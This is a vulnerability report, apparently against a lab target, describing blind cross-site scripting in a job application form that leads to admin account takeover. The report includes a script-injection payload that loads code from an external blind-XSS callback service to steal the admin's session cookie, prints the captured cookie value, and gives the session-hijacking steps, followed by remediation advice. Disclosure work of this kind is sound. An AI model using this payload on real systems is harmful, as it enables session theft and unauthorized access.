## Title
Blind XSS - HireFlow

## Description
**Affected URL:** https://hireflow.pwnedbox.site/

**Affected Parameter / Field:** `First name` and `Last name` (Job Application Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists in the **First name** and **Last name** fields of the public job application form (`https://hireflow[.]pwnedbox.site/apply.php?job=1`). User-supplied input submitted when applying for a role is stored in the backend database and rendered unescaped inside the **Recent applications** table on the administrative dashboard (`/admin/index.php`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an unauthenticated attacker can inject an external script payload (`<script src=...>`) that executes automatically as soon as a recruiter or administrator logs into the dashboard—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Navigate to `https://hireflow[.]pwnedbox.site/apply.php?job=1`, fill in valid details for **Email** and upload a **Resume**, enter `'"><script src="https://xss[.]report/c/{account_name}"></script>` into **First name** and **Last name**, and submit the application.
2. Log in to the recruiter/admin portal (`https://hireflow[.]pwnedbox.site/admin/login.php`), which redirects to the admin dashboard (`https://hireflow[.]pwnedbox.site/admin/index.php`).
3. Observe on `xss[.]report` that the Blind XSS callback fires immediately upon loading `/admin/index.php`—capturing the admin URL, screenshot, and non-`HttpOnly` `PHPSESSID` cookie (`067939259f13d9700caa0d91b5fb9c29`).
4. In an unauthenticated browser session, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://hireflow[.]pwnedbox.site/admin/index.php` to confirm full administrative access.

## POC (Proof of Concept)
**1. Submit job application form with payload in input fields on https://hireflow.pwnedbox.site/**

<img width="1600" height="799" alt="image" src="https://github.com/user-attachments/assets/20c0e2c1-fe28-4356-9927-55fd2981aa9a" />


**2. Log in as admin to trigger payload on dashboard**

<img width="1000" height="399" alt="image" src="https://github.com/user-attachments/assets/3f3b75ef-22a4-4c2d-ada6-82670ed3d4e6" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1000" height="507" alt="image" src="https://github.com/user-attachments/assets/4d7886e1-524b-4c4b-8c20-e7846601660c" />


**4. Use cookie of admin in normal user's browser session**

<img width="1000" height="470" alt="image" src="https://github.com/user-attachments/assets/dc7de68f-170e-476a-99fb-2433b6c4aee8" />


**5. Observe admin account takeover**

<img width="1000" height="469" alt="image" src="https://github.com/user-attachments/assets/3de861cb-3f49-48ee-a20b-a331fbd62f8c" />


## Impact
An unauthenticated external attacker can achieve **full administrative account takeover** simply by submitting a job application—without even requiring the administrator to open the individual candidate profile, since the payload executes directly on the main `/admin/index.php` dashboard. Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged recruiter/admin sessions.
* Access, download, modify, or delete all confidential candidate resumes, personal information, and job postings.
* Deface the platform or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Context-Aware Output Encoding:** Encode all user-supplied job application fields (`First name`, `Last name`, `Phone`, `Current location`, `Cover letter`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`) before rendering them inside `/admin/index.php` and `/admin/candidates.php`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
